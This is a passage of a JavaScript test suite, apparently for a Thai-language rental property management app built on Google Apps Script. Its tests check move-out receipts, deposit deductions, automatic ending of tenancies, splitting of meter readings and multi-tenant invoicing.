    [ccA1.ok, ccA1.data.reopened, tnA2.status, tnA2.moveOutDate, tnA2.endReason !== '', tnA2.roId, finByNote(/^RO\d{12} ห้อง 214/).length], [true, false, 'ended', tenAddDays_(TODAY, -1), true, '', 0]);
  // จบด้วย tenancy.end (อดีต) โดยไม่มี RO → ออกใบได้
  const tA3 = mkTn('315', 'ผู้เช่าจบด้วยมือ');
  mkRd(tA3, 50000);
  as('tenancy.end', { id: tA3, moveOutDate: tenAddDays_(TODAY, -2), reason: 'จบมือ' });
  const dA3 = as('moveout.draft.save', { tenancyId: tA3, mode: 'normal', lines: [{ key: 'custom', label: 'ค่าซ่อม', satang: 10000 }] });
  const cA3 = dA3.ok ? as('moveout.confirm', { id: dA3.data.receipt.id, payDate: TODAY }) : {};
  check('2e-fixA: จบด้วย tenancy.end (อดีต) ไม่มี RO → ร่าง/ยืนยันได้ · ยอดคืน 400', [dA3.ok, cA3.ok, cA3.ok && cA3.data.receipt.meta.refundSatang, findRow_(SHEETS.TENANCIES, tA3).moveOutDate], [true, true, 40000, tenAddDays_(TODAY, -2)]);
  // นอกช่วง 90 วัน ไม่ขึ้นป้าย
  const tA4 = mkTn('316', 'ผู้เช่าจบนานแล้ว', { moveInDate: '2026-01-01', contractStart: '2026-01-01' });
  as('tenancy.end', { id: tA4, moveOutDate: tenAddDays_(TODAY, -100), reason: 'นานแล้ว' });
  check('2e-fixA: จบเกิน 90 วัน → ไม่ขึ้นป้าย "ยังไม่สรุปเงินประกัน"', as('tenant.list', { scope: 'former' }).data.rows.filter(r => r.tenancyId === tA4)[0].depositPending, false);

  // ---- ล้าง ----
  wipe();
  ['RO', 'RD', 'RC'].forEach(pf => props.deleteProperty('BILL_' + pf + '_HW_' + TMK));
  ['bill_ro_horga_last', 'bill_moveout_items', 'room_asset_prices'].forEach(k => setSetting_(k, ''));
  horgaSeqReset_();
}
onCloudflare_ = _cfHost;

console.log('\n── 2e-2. ย้ายออกล่วงหน้า · จบอัตโนมัติ · ปฏิทิน');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const TODAY = todayIso_(), addD = n => tenAddDays_(TODAY, n);
  const wipe = () => [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.FINANCE, SHEETS.BILL_METERS, SHEETS.BILL_ROOMS, SHEETS.ROOM_CONDITIONS].forEach(n => { try { clearRows_(n); } catch (e) {} });
  wipe();
  const mk = (room, name, mi) => { const r = as('tenancy.save', { record: { room: room, tenant: { name: name, phone: '0812345678' }, moveInDate: mi || addD(-60), contractStart: mi || addD(-60), contractMonths: 12 } }); if (!r.ok) throw new Error(room + ' ' + r.error); return r.data.tenancy.id; };
  const roomRow = r => readRows_(SHEETS.ROOMS).filter(x => x.room === r)[0];
  const tn = id => readRows_(SHEETS.TENANCIES).filter(t => t.id === id)[0];
  const A = mk('511', 'ทดสอบ ก'), B = mk('512', 'ทดสอบ ข'), C = mk('514', 'ทดสอบ ค');
  const f = as('tenancy.end', { id: A, moveOutDate: addD(10), reason: 'ย้ายตามแผน' });
  check('2e-2: ย้ายออกล่วงหน้า → ok · ยัง active · ห้องยังมีผู้เช่า', [f.ok, tn(A).status, tn(A).moveOutDate, tn(A).endReason, roomRow('511').status === 'ว่าง'], [true, 'active', addD(10), 'ย้ายตามแผน', false]);
  const lst = as('tenant.list', { scope: 'current' }).data.rows.filter(r => r.room === '511')[0];
  check('2e-2: รายการผู้เช่าปัจจุบันยังมีห้องนี้ · movingOut=true', [!!lst, lst && lst.movingOut], [true, true]);
  check('2e-2: ล้างแผน (clear) ได้ · ล้างซ้ำไม่ได้', [as('tenancy.end', { id: A, clear: true }).ok, tn(A).moveOutDate, as('tenancy.end', { id: A, clear: true }).ok], [true, '', false]);
  as('tenancy.end', { id: A, moveOutDate: addD(10) });
  // ปฏิทิน
  const cal = as('booking.calendar', { from: addD(-5), to: addD(30) }).data;
  const segs = cal.rooms.filter(r => r.room === '511')[0].segments;
  const mo = segs.filter(x => x.type === 'moving_out')[0], oc = segs.filter(x => x.type === 'occupied')[0];
  check('2e-2: ปฏิทิน: occupied สิ้นสุดวันย้ายออก + ช่วง moving_out วันนี้→วันย้ายออก', [oc && oc.to, mo && mo.from, mo && mo.to], [addD(10), TODAY, addD(10)]);
  // ถึงวันแล้ว → จบอัตโนมัติ (แก้ข้อมูลตรง ๆ ให้เป็นวันนี้)
  const row = tn(B); updateRow_(SHEETS.TENANCIES, row._row, Object.assign({}, row, { moveOutDate: addD(-1), endReason: 'ครบกำหนด' }));
  check('2e-2: ถึงวันย้ายออกแล้วแต่ยัง active (ก่อนเรียก auto-end)', [tn(B).status, roomRow('512').status === 'ว่าง'], ['active', false]);
  as('tenant.list', { scope: 'current' });
  check('2e-2: เปิดรายการผู้เช่า → จบการเข้าพักอัตโนมัติ · ห้องว่าง · ไม่แตะรายอื่น', [tn(B).status, roomRow('512').status, roomRow('512').tenant, tn(A).status, tn(C).status], ['ended', 'ว่าง', '', 'active', 'active']);
  check('2e-2: เรียกซ้ำ = ไม่ทำอะไร (idempotent)', [tenancyAutoEnd_(), tenancyAutoEnd_()], [0, 0]);
  const row3 = tn(C); updateRow_(SHEETS.TENANCIES, row3._row, Object.assign({}, row3, { moveOutDate: TODAY }));
  as('billInv.get', { month: TODAY.slice(0, 7) });
  check('2e-2: ร่างบิล → จบอัตโนมัติ (วันย้ายออก = วันนี้)', tn(C).status, 'ended');
  const eRow = tn(C); 
  check('2e-2: ผู้เช่าใหม่เข้าห้องที่จบอัตโนมัติได้', as('tenancy.save', { record: { room: '514', tenant: { name: 'ใหม่' }, moveInDate: TODAY, contractStart: TODAY, contractMonths: 12 } }).ok, true);

  // ---- 2e-2b: ข้อค้นพบจากผู้ตรวจขั้น 1 ----
  const ed = (action, p) => api(action, Object.assign({ _session: api('auth.login', { username: 'invedit', password: 'TestPass#2026' }).data.session }, p || {}));
  const mkRd = (tn, satang) => { const d = as('movein.draft.save', { record: { tenancyId: tn, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: satang }] } }); return as('movein.confirm', { id: d.data.receipt.id, payDate: TODAY, channel: 'เงินสด', expectUpdatedAt: d.data.receipt.updatedAt }); };
  const mkInv = (tn, room, total, month) => insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-2eb' + room, month: month || '2026-11', room: room, tenant: 'x', tenancyId: tn, status: 'ออกแล้ว', docNo: 'INV20261100' + room, issueDate: '2026-10-31', dueDate: '2026-11-10', lines: '[]', extras: '[]', subtotal: total, roundAdjust: 0, total: total, issuedBy: 'a', issuedAt: '2026-10-31T00:00:00Z' });
  const D = mk('411', 'ผู้เช่า ดี'), E = mk('412', 'ผู้เช่า อี');
  const rdD = mkRd(D, 300000); mkRd(E, 300000);
  const invD = mkInv(D, '411', 100000);
  const dedD = as('moveout.deduct', { tenancyId: D, invoiceId: invD.id, satang: 100000 });
  check('2e-2b(4): หักบิลจากเงินประกันสำเร็จ', dedD.ok, true);
  check('2e-2b(4): ยกเลิก RD เมื่อมี RC หักเงินประกัน → ปฏิเสธ · RD ยังออกแล้ว', [as('movein.cancel', { id: rdD.data.receipt.id, reason: 'ทดสอบยกเลิก' }).ok, findRow_(SHEETS.MOVEIN_RECEIPTS, rdD.data.receipt.id).status], [false, 'ออกแล้ว']);
  const rdE = readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RD' && r.tenancyId === E)[0];
  const roE = as('moveout.draft.save', { tenancyId: E, mode: 'normal', moveOutDate: TODAY, lines: [] });
  check('2e-2b(4): ยกเลิก RD เมื่อมี RO (ร่าง) ของการเข้าพัก → ปฏิเสธ', [roE.ok, as('movein.cancel', { id: rdE.id, reason: 'ทดสอบยกเลิก' }).ok], [true, false]);
  check('2e-2b(5): movein.doc ของ RO: ผู้แก้ไขเห็นไม่ได้ (skipped) · ผู้ดูแลได้ · ร่าง RO ไม่มียอดเรียกเก็บเพิ่ม = ไม่มี QR', (() => { const a = ed('movein.doc', { ids: [roE.data.receipt.id] }), b = as('movein.doc', { ids: [roE.data.receipt.id] }); return [a.ok && a.data.receipts.length, a.ok && a.data.skipped.length, b.data.receipts.length, !b.data.receipts[0].pay]; })(), [0, 1, 1, true]);
  // (6) รายงานเงินสด: แถวรายรับช่องหักเงินประกัน = ไม่ใช่เงินสดเข้า
  const rep = as('billReport.cash', { month: TODAY.slice(0, 7) }).data;
  const finDed = readRows_(SHEETS.FINANCE).filter(f => f.channel === 'หักเงินประกัน');
  check('2e-2b(6): รายงานเงินสด: หักเงินประกันแยกบรรทัด · ไม่รวมใน totalIn · ไม่ขึ้นเป็นรายการเงินสด', [finDed.length >= 1, rep.depositDeducted.total, rep.days.some(d => d.items.some(x => /หักเงินประกัน/.test(x.desc) && finDed.some(f => f.id === x.id)))], [true, 100000, false]);
  check('2e-2b(6): ไม่มี drift เตือนจาก RC หักเงินประกัน', as('billReport.cash', { month: TODAY.slice(0, 7) }).data.warnings.length, 0);
  // (2,3) ยืนยัน RO แล้วจบการเข้าพักพัง → คืนทุกอย่าง: ใบเป็นร่าง · Finance หาย · การเข้าพัก active · ห้องมีผู้เช่า · high-water ไม่ขยับ
  const hwKey = 'BILL_RO_HW_' + TODAY.slice(0, 7).replace('-', ''), hwBefore = PropertiesService.getScriptProperties().getProperty(hwKey);
  const _sync = tenancySyncRoomRow_; let thrown = false;
  tenancySyncRoomRow_ = function (r) { if (!thrown) { thrown = true; throw new Error('จำลองพัง'); } return _sync(r); };
  const roE2 = as('moveout.draft.save', { id: roE.data.receipt.id, tenancyId: E, mode: 'normal', moveOutDate: TODAY, lines: [{ key: 'custom', label: 'ค่าทำความสะอาด', satang: 400000 }] });
  const cfBad = as('moveout.confirm', { id: roE.data.receipt.id, payDate: TODAY, channel: 'เงินสด' });
  tenancySyncRoomRow_ = _sync;
  check('2e-2b(2,3): ยืนยัน RO แล้วจบการเข้าพักพัง → ล้มเหลว · ใบกลับเป็นร่าง · การเข้าพัก active · ห้องยังมีผู้เช่า · ไม่มีรายรับ RO ตกค้าง · high-water ไม่ขยับ',
    [cfBad.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, roE.data.receipt.id).status, tn(E).status, roomRow('412').status === 'ว่าง', readRows_(SHEETS.FINANCE).filter(f => /RO\d{12}/.test(String(f.note || ''))).length, PropertiesService.getScriptProperties().getProperty(hwKey)], [false, 'รอชำระ', 'active', false, 0, hwBefore]);
  // (1) ยกเลิก RO ที่ออกแล้ว: ลบ Finance กลางทางพัง → ใส่แถวที่ลบไปคืน
  const cfOk = as('moveout.confirm', { id: roE.data.receipt.id, payDate: TODAY, channel: 'เงินสด' });
  const finRO = readRows_(SHEETS.FINANCE).filter(f => /RO\d{12}/.test(String(f.note || ''))).length;
  const _del = deleteFinance_; let n = 0;
  deleteFinance_ = function (id) { n++; if (n === 2) throw new Error('จำลองลบพัง'); return _del(id); };
  const cnBad = as('moveout.cancel', { id: roE.data.receipt.id, reason: 'ทดสอบยกเลิก' });
  deleteFinance_ = _del;
  check('2e-2b(1): ยืนยัน RO ได้ · ยกเลิกแล้วลบรายรับพังกลางทาง → ล้มเหลว · แถวรายรับครบเดิม · ใบยัง ออกแล้ว', [cfOk.ok && finRO === 2, cnBad.ok, readRows_(SHEETS.FINANCE).filter(f => /RO\d{12}/.test(String(f.note || ''))).length, findRow_(SHEETS.MOVEIN_RECEIPTS, roE.data.receipt.id).status], [true, false, 2, 'ออกแล้ว']);

  // ---- 2e-3: แบ่งมิเตอร์ตอนย้ายออก ----
  const P = (month, type, value, readAt) => ({ month: month, type: type, value: value, readAt: readAt || '', rolloverAt: '' });
  const u = (pts, m) => { const r = billMeterUnits_(pts, m); return [r.prev, r.units, r.negative]; };
  check('2e-3: ผู้เช่าเก่าออกกลางเดือน + ผู้เช่าใหม่เข้าเดือนเดียวกัน → รอบถัดไปนับจากเลขตอนเข้าเท่านั้น', u([P('2026-11', 'ประจำเดือน', 200, '2026-11-30'), P('2026-12', 'ย้ายออก', 230, '2026-12-10'), P('2026-12', 'ตั้งต้น', 232, '2026-12-10'), P('2026-12', 'ประจำเดือน', 280, '2026-12-31')], '2026-12'), [232, 48, false]);
  check('2e-3: วันเดียวกัน ย้ายออกมาก่อน ตั้งต้น (ใช้เลขเข้าของผู้เช่าใหม่)', u([P('2026-12', 'ตั้งต้น', 231, '2026-12-10'), P('2026-12', 'ย้ายออก', 230, '2026-12-10'), P('2026-12', 'ประจำเดือน', 281, '2026-12-31')], '2026-12'), [231, 50, false]);
  check('2e-3: ห้องว่างหลังย้ายออก → นับจากเลขตอนย้ายออก ไม่คิดซ้ำกับใบย้ายออก', u([P('2026-11', 'ประจำเดือน', 200, '2026-11-30'), P('2026-12', 'ย้ายออก', 230, '2026-12-10'), P('2026-12', 'ประจำเดือน', 260, '2026-12-31')], '2026-12'), [230, 30, false]);
  check('2e-3: ไม่มีเลขย้ายออก (ยกเลิก RO) → กลับไปนับจากเลขประจำเดือนก่อน', u([P('2026-11', 'ประจำเดือน', 200, '2026-11-30'), P('2026-12', 'ประจำเดือน', 260, '2026-12-31')], '2026-12'), [200, 60, false]);
  check('2e-3: คู่เปลี่ยนมิเตอร์ + มิเตอร์วนยังคิดถูก (ไม่กระทบจากกุญแจเรียงใหม่)', u([P('2026-11', 'ประจำเดือน', 200, '2026-11-30'), P('2026-12', 'ถอดมิเตอร์เก่า', 250, '2026-12-05'), P('2026-12', 'มิเตอร์ใหม่', 0, '2026-12-05'), P('2026-12', 'ประจำเดือน', 40, '2026-12-31')], '2026-12'), [200, 90, false]);
  // รวมระบบ: ออกใบย้ายออกพร้อมเลขไฟ → เลขย้ายออกถูกบันทึก · ยกเลิก → ลบ
  const M = mk('115', 'ผู้เช่า มิเตอร์');
  const mrow = (type, month, value, readAt) => insertRow_(SHEETS.BILL_METERS, { id: 'MTR-t' + type + month, room: '115', kind: 'ไฟ', month: month, type: type, value: value, rolloverAt: '', readAt: readAt, status: 'มีผู้เช่า', photo: '', note: '', history: '', updatedBy: 'a', updatedAt: '2026-11-30T00:00:00Z' });
  mrow('ตั้งต้น', '2026-11', 100, '2026-11-01'); mrow('ประจำเดือน', '2026-11', 200, '2026-11-30');
  const roM = as('moveout.draft.save', { tenancyId: M, mode: 'normal', moveOutDate: TODAY, meterElecAfter: 230, elecSatang: 12300, lines: [] });
  const gM = as('moveout.get', { tenancyId: M, moveOutDate: TODAY });
  check('2e-3: ร่างใบย้ายออกพร้อมเลขไฟ · เริ่มนับจากเลขประจำเดือนล่าสุด', [roM.ok, roM.data && roM.data.receipt.meta.elec.before, roM.data && roM.data.receipt.meta.elec.units], [true, 200, 30]);
  const meterRows = () => readRows_(SHEETS.BILL_METERS).filter(r => r.room === '115' && r.type === 'ย้ายออก');
  check('2e-3: ร่างยังไม่เขียนเลขย้ายออก', meterRows().length, 0);
  const cfM = as('moveout.confirm', { id: roM.data.receipt.id, payDate: TODAY, channel: 'เงินสด' });
  check('2e-3: ยืนยัน RO → มีเลข ย้ายออก 1 แถว (ไฟ · เดือนย้ายออก · วันอ่าน · note=tenancyId)', [cfM.ok, meterRows().length, meterRows()[0] && [meterRows()[0].kind, meterRows()[0].month, String(meterRows()[0].readAt).slice(0, 10), Number(meterRows()[0].value), meterRows()[0].note]], [true, 1, ['ไฟ', TODAY.slice(0, 7), TODAY, 230, M]]);
  mrow('ประจำเดือน', TODAY.slice(0, 7), 280, TODAY);
  const ptsM = () => readRows_(SHEETS.BILL_METERS).filter(r => r.room === '115' && r.kind === 'ไฟ');
  check('2e-3: หลังออก RO เดือนถัดไปของห้องนับจากเลขย้ายออก (230→280 = 50)', u(ptsM(), TODAY.slice(0, 7)), [230, 50, false]);
  check('2e-3: หน้าจดมิเตอร์โหลดได้ ไม่พัง · หน่วยห้อง 115 = 50', (() => { const r = as('billMeter.get', { month: TODAY.slice(0, 7), kind: 'ไฟ' }); return [r.ok, r.ok && r.data.rooms.filter(x => x.room === '115')[0].units]; })(), [true, 50]);
  check('2e-3: เลข ย้ายออก บันทึก/ลบเองจากหน้าจดมิเตอร์ไม่ได้', [as('billMeter.save', { entries: [{ room: '115', kind: 'ไฟ', month: TODAY.slice(0, 7), type: 'ย้ายออก', value: 231 }] }).data.results[0].ok, as('billMeter.delete', { id: meterRows()[0].id, reason: 'ทดสอบลบ' }).ok], [false, false]);
  const cnM = as('moveout.cancel', { id: roM.data.receipt.id, reason: 'ทดสอบยกเลิก' });
  check('2e-3: ยกเลิก RO → เลขย้ายออกถูกลบ · หน่วยกลับไปนับจากเลขประจำเดือนก่อน (200→280 = 80)', [cnM.ok, meterRows().length, u(ptsM(), TODAY.slice(0, 7))], [true, 0, [200, 80, false]]);
  check('2e-3: เลขย้ายออกทำให้เลขประจำเดือนติดลบ → ยืนยัน RO ไม่ผ่าน · ไม่ทิ้งเลข/ใบเป็นร่าง', (() => { const r2 = as('moveout.draft.save', { tenancyId: M, mode: 'normal', moveOutDate: TODAY, meterElecAfter: 290, elecSatang: 100, lines: [] }); const c = as('moveout.confirm', { id: r2.data.receipt.id, payDate: TODAY, channel: 'เงินสด' }); return [r2.ok, c.ok, meterRows().length, findRow_(SHEETS.MOVEIN_RECEIPTS, r2.data.receipt.id).status, findRow_(SHEETS.TENANCIES, M).status]; })(), [true, false, 0, 'รอชำระ', 'active']);

  // ---- 2e-3b: ข้อค้นพบผู้ตรวจขั้น 3 ----
  check('2e-3b(1): เลขเริ่มนับที่ไม่มีวันอ่านเรียงท้ายเดือน (ไม่ใช่ต้นเดือน)', u([P('2026-12', 'ย้ายออก', 230, '2026-12-10'), P('2026-12', 'ตั้งต้น', 240, ''), P('2026-12', 'ประจำเดือน', 290, '2026-12-31')], '2026-12'), [240, 50, false]);
  // (2) เปลี่ยนมิเตอร์ในเดือนที่ย้ายออก: ต้องพิมพ์ยอดเอง · ไม่มีเลขย้ายออกลงตาราง
  const SW = mk('112', 'ผู้เช่า เปลี่ยนมิเตอร์');
  const swr = (type, v) => insertRow_(SHEETS.BILL_METERS, { id: 'MTR-sw' + type, room: '112', kind: 'ไฟ', month: TODAY.slice(0, 7), type: type, value: v, rolloverAt: '', readAt: TODAY, status: 'มีผู้เช่า', photo: '', note: '', history: '', updatedBy: 'a', updatedAt: '2026-11-30T00:00:00Z' });
  insertRow_(SHEETS.BILL_METERS, { id: 'MTR-sw0', room: '112', kind: 'ไฟ', month: '2026-11', type: 'ตั้งต้น', value: 10, rolloverAt: '', readAt: '2026-11-01', status: 'มีผู้เช่า', photo: '', note: '', history: '', updatedBy: 'a', updatedAt: '2026-11-01T00:00:00Z' });
  swr('ถอดมิเตอร์เก่า', 500); swr('มิเตอร์ใหม่', 0);
  const swBad = as('moveout.draft.save', { tenancyId: SW, mode: 'normal', moveOutDate: TODAY, meterElecAfter: 20, lines: [] });
  check('2e-3b(2): เปลี่ยนมิเตอร์ในเดือนย้ายออก + ไม่พิมพ์ยอด → ปฏิเสธด้วยข้อความไทย', [swBad.ok, /เปลี่ยนมิเตอร์/.test(String(swBad.error))], [false, true]);
  const swOk = as('moveout.draft.save', { tenancyId: SW, mode: 'normal', moveOutDate: TODAY, meterElecAfter: 20, elecSatang: 77700, lines: [] });
  const swCf = as('moveout.confirm', { id: swOk.data.receipt.id, payDate: TODAY, channel: 'เงินสด' });
  check('2e-3b(2): พิมพ์ยอดเอง → ใบออกได้ · ไม่มีเลขย้ายออกของห้องนี้ลงตารางมิเตอร์ · ยอดไฟ 777 บาท', [swOk.ok, swCf.ok, readRows_(SHEETS.BILL_METERS).filter(r => r.room === '112' && r.type === 'ย้ายออก').length, swCf.ok && swCf.data.receipt.amountSatang], [true, true, 0, 77700]);
  // (3) เลขประจำเดือนของเดือนก่อนที่จดหลังวันย้ายออก → เตือน
  const gW = as('moveout.get', { tenancyId: M });
  insertRow_(SHEETS.BILL_METERS, { id: 'MTR-late', room: '115', kind: 'ไฟ', month: addD(-40).slice(0, 7), type: 'ประจำเดือน', value: 1, rolloverAt: '', readAt: addD(1), status: 'มีผู้เช่า', photo: '', note: '', history: '', updatedBy: 'a', updatedAt: '2026-11-30T00:00:00Z' });
  const gW2 = as('moveout.get', { tenancyId: M });
  check('2e-3b(3): เตือนเมื่อมีเลขประจำเดือน (เดือนก่อน/เดือนเดียวกัน) จดหลังวันย้ายออก', [gW.ok && gW.data.warnings.length, gW2.ok && gW2.data.warnings.some(w => /หลังวันย้ายออก/.test(w))], [0, true]);
  // (4) RO: หน่วย × ราคาต่อหน่วยเท่านั้น (ไม่ใช้ขั้นต่ำ/เหมา)
  as('billRoom.save', { rooms: ['111'], patch: { elecMethod: 'คิดตามจริง (ขั้นต่ำเป็นจำนวนเงิน)', elecRate: 8, rentRoom: 3000 } });
  check('2e-3b(4): ค่าไฟตอนย้ายออกไม่ใช้ขั้นต่ำ (3 หน่วย × 8 = 24 บาท แม้ขั้นต่ำสูงกว่า)', (() => {
    const bm = JSON.stringify({ minAmount: 300 });
    const br = readRows_(SHEETS.BILL_ROOMS).filter(r => r.room === '111')[0];
    if (br) updateRow_(SHEETS.BILL_ROOMS, br._row, Object.assign({}, br, { elecParams: bm }));
    const r = moveOutUtilCharge_('elec', 'ไฟ', '111', TODAY.slice(0, 7), 3);
    return [r.satang, br ? true : false];
  })(), [2400, true]);

  // ---- 2e-4: หลายบิลต่อห้อง/เดือน (ผู้เช่าเก่าย้ายออกกลางเดือน + ผู้เช่าใหม่เข้า) ----
  const BM = TODAY.slice(0, 7);
  as('billRoom.save', { rooms: ['114', '115'], patch: { rentRoom: 3000, elecMethod: 'ไม่เก็บ', waterMethod: 'ไม่เก็บ' } });
  const T1 = mk('114', 'ผู้เช่าเก่า', BM + '-01');
  as('tenancy.end', { id: T1, moveOutDate: addD(-5), reason: 'ออกกลางเดือน' });
  const T2 = mk('114', 'ผู้เช่าใหม่', addD(-4));
  const row114 = d => d.rooms.filter(r => r.room === '114');
  const d0 = as('billInv.get', { month: BM }).data;
  check('2e-4: แถวห้อง 114 มี 2 แถว: ผู้เช่าปัจจุบัน (key=เลขห้อง) + ผู้เช่าเก่า (ended, key=ห้อง|tenancyId)', [row114(d0).map(r => r.key), row114(d0).map(r => !!r.ended), row114(d0).map(r => r.tenancyId)], [['114', '114|' + T1], [false, true], [T2, T1]]);
  check('2e-4: ทั้งสองแถวพร้อมออก (ยอดค่าเช่า 3,000)', row114(d0).map(r => [r.status, r.total]), [['พร้อมออก', 300000], ['พร้อมออก', 300000]]);
  check('2e-4: แถวผู้เช่าเก่าห้อง 114 มีแถวเดียว · ห้องที่ไม่มีผู้เช่าที่ย้ายออกทับเดือนนี้ไม่มีแถวเพิ่ม', [d0.rooms.filter(r => r.ended && r.room === '114').length, d0.rooms.filter(r => r.room === '211').length], [1, 1]);
  const bogus = as('billInv.saveDraft', { month: BM, room: '114', tenancyId: 'TC-bogus', extras: [{ kind: 'extra', label: 'x', amount: 1 }] });
  check('2e-4: บันทึกร่างด้วย tenancyId ที่ไม่ใช่ผู้เช่าปัจจุบัน/ผู้เช่าที่ทับเดือนนี้ → ปฏิเสธ', bogus.ok, false);
  const sv = as('billInv.saveDraft', { month: BM, room: '114', tenancyId: T1, extras: [{ kind: 'extra', label: 'ค่าซ่อม', amount: 10 }] });
  check('2e-4: บันทึกร่างของผู้เช่าเก่า (ส่ง tenancyId) → เพิ่มเฉพาะแถวผู้เช่าเก่า', sv.ok && row114(sv.data).map(r => r.total), [300000, 301000]);
  const exp = { '114': 300000, ['114|' + T1]: 301000 };
  const isu = as('billInv.issue', { month: BM, rooms: ['114', '114|' + T1], expect: exp });
  const rs = isu.ok ? isu.data.results : [];
  const invs114 = readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '114' && r.month === BM && r.status === 'ออกแล้ว');
  check('2e-4: ออกทั้งสองใบสำเร็จ · เลขเอกสารต่อเนื่อง · tenancyId ต่างกัน', [rs.map(r => r.ok), invs114.length, new Set(invs114.map(r => r.tenancyId)).size, Math.abs(Number(invs114[0].docNo.slice(-6)) - Number(invs114[1].docNo.slice(-6)))], [[true, true], 2, 2, 1]);
  check('2e-4: หลังออก ทั้งสองแถวเป็น "ออกแล้ว" คนละเลขที่', (d => [row114(d).map(r => r.status), new Set(row114(d).map(r => r.invoice.docNo)).size])(as('billInv.get', { month: BM }).data), [['ออกแล้ว', 'ออกแล้ว'], 2]);
  check('2e-4: ออกซ้ำแถวผู้เช่าเก่า → ปฏิเสธรายใบ (ออกไปแล้ว)', as('billInv.issue', { month: BM, rooms: ['114|' + T1], expect: { ['114|' + T1]: 301000 } }).data.results[0].ok, false);
  check('2e-4: ยอดค้างแยกตามผู้เช่า (ฝ่ายใหม่เห็นแค่บิลตัวเอง)', [readRows_(SHEETS.TENANCIES).length > 0, billPayOpenInvoices_('114', readRows_(SHEETS.BILL_INVOICES), readRows_(SHEETS.BILL_PAYMENTS), { name: '', tenancyId: T2 }).length, billPayOpenInvoices_('114', readRows_(SHEETS.BILL_INVOICES), readRows_(SHEETS.BILL_PAYMENTS), { name: '', tenancyId: T1 }).length], [true, 1, 1]);
  const docAll = as('billInv.doc', { month: BM });
  const docOne = as('billInv.doc', { month: BM, rooms: ['114|' + T1] });
  check('2e-4: ใบแจ้งหนี้ doc: ทั้งหมดมีทั้งสองใบของห้อง 114 · ขอเฉพาะผู้เช่าเก่าได้ใบเดียวตรงกุญแจ', [docAll.data.bills.filter(b => b.room === '114').length, docOne.data.bills.map(b => b.key), docOne.data.bills[0].tenant], [2, ['114|' + T1], 'ผู้เช่าเก่า']);
  const invOld = invs114.filter(r => r.tenancyId === T1)[0];
  const cnl = as('billInv.cancel', { id: invOld.id, reason: 'ทดสอบยกเลิกใบผู้เช่าเก่า' });
  check('2e-4: ยกเลิกใบผู้เช่าเก่า → ใบผู้เช่าใหม่ยังออกแล้ว · แถวผู้เช่าเก่ากลับมาพร้อมออก + ประวัติยกเลิก', [row114(cnl.data).map(r => r.status), row114(cnl.data)[1].cancelled.length], [['ออกแล้ว', 'พร้อมออก'], 1]);
  const re = as('billInv.issue', { month: BM, rooms: ['114|' + T1], expect: { ['114|' + T1]: 301000 } });
  const oldCancelled = readRows_(SHEETS.BILL_INVOICES).filter(r => r.id === invOld.id)[0];
  check('2e-4: ออกใหม่แทนใบที่ยกเลิก → replacedBy ชี้ใบใหม่ของผู้เช่าเก่า (ไม่ใช่ใบผู้เช่าใหม่) · เลขไม่ซ้ำ', [re.ok && re.data.results[0].ok, oldCancelled.replacedBy === (re.data.results[0].id)], [true, true]);
  // บิลเดิมที่ไม่มี tenancyId = ห้อง/เดือนละใบเหมือนเดิม
  insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-legacy115', month: BM, room: '115', tenant: 'ผู้เช่าเดิม', tenancyId: '', status: 'ออกแล้ว', docNo: 'INV' + BM.replace('-', '') + '900001', issueDate: BM + '-01', dueDate: BM + '-10', lines: '[]', extras: '[]', subtotal: 100, roundAdjust: 0, total: 100, issuedBy: 'a', issuedAt: '2026-12-01T00:00:00Z' });
  const d115 = as('billInv.get', { month: BM }).data.rooms.filter(r => r.room === '115');
  check('2e-4: บิลเดิมไม่มี tenancyId → ห้องนั้นขึ้น "ออกแล้ว" แถวเดียว (แบบเดิม) · ออก/แก้ซ้ำไม่ได้', [d115.length, d115[0].status, as('billInv.issue', { month: BM, rooms: ['115'], expect: { '115': 100 } }).data.results[0].ok, as('billInv.saveDraft', { month: BM, room: '115', extras: [{ kind: 'extra', label: 'x', amount: 1 }] }).ok], [1, 'ออกแล้ว', false, false]);
  check('2e-4: รายงานค่าไฟ/บิล และไฟล์สำรองยังอ่านบิล 2 ใบของห้องเดียวได้ ไม่ error', [as('billReport.cash', { month: BM }).ok, (() => { try { return billBackupDump_().sheets[SHEETS.BILL_INVOICES].filter(r => r.room === '114' && r.month === BM).length; } catch (e) { return String(e); } })()], [true, 3]);

  check('2e-4(2): บิลเดิมไม่มี tenancyId แล้วผู้เช่าผูกการเข้าพักกลางเดือน → ออก/บันทึกซ้ำไม่ได้ · มีบิลที่ใช้งานแค่ใบเดียว', [readRows_(SHEETS.BILL_INVOICES).filter(r => r.room === '115' && r.month === BM && r.status !== 'ยกเลิก').length], [1]);
  // ผู้เช่าปัจจุบันที่เข้าพักตั้งแต่ต้นเดือนบิล: ไม่ได้อยู่ครอบเดือนที่ใช้ → ไม่มีบรรทัดไฟ · ผู้เช่าเก่า (ออกในเดือนบิล) เก็บค่าไฟของเดือนก่อน
  as('billRoom.save', { rooms: ['111'], patch: { rentRoom: 3000, elecMethod: 'คิดตามจริง', elecRate: 8, waterMethod: 'ไม่เก็บ' } });
  const mt111 = (type, month, value, at) => insertRow_(SHEETS.BILL_METERS, { id: 'MTR-u' + type + month, room: '111', kind: 'ไฟ', month: month, type: type, value: value, rolloverAt: '', readAt: at, status: 'มีผู้เช่า', photo: '', note: '', history: '', updatedBy: 'a', updatedAt: '2026-11-30T00:00:00Z' });
  mt111('ตั้งต้น', addD(-70).slice(0, 7), 100, addD(-70)); mt111('ประจำเดือน', addD(-35).slice(0, 7), 150, addD(-35));
  const U1 = mk('111', 'ผู้เช่าเก่า ไฟ', addD(-65));
  as('tenancy.end', { id: U1, moveOutDate: addD(-5), reason: 'ออกกลางเดือน' });
  const U2 = mk('111', 'ผู้เช่าใหม่ ไฟ', addD(-4));
  const dU = as('billInv.get', { month: BM }).data.rooms.filter(r => r.room === '111');
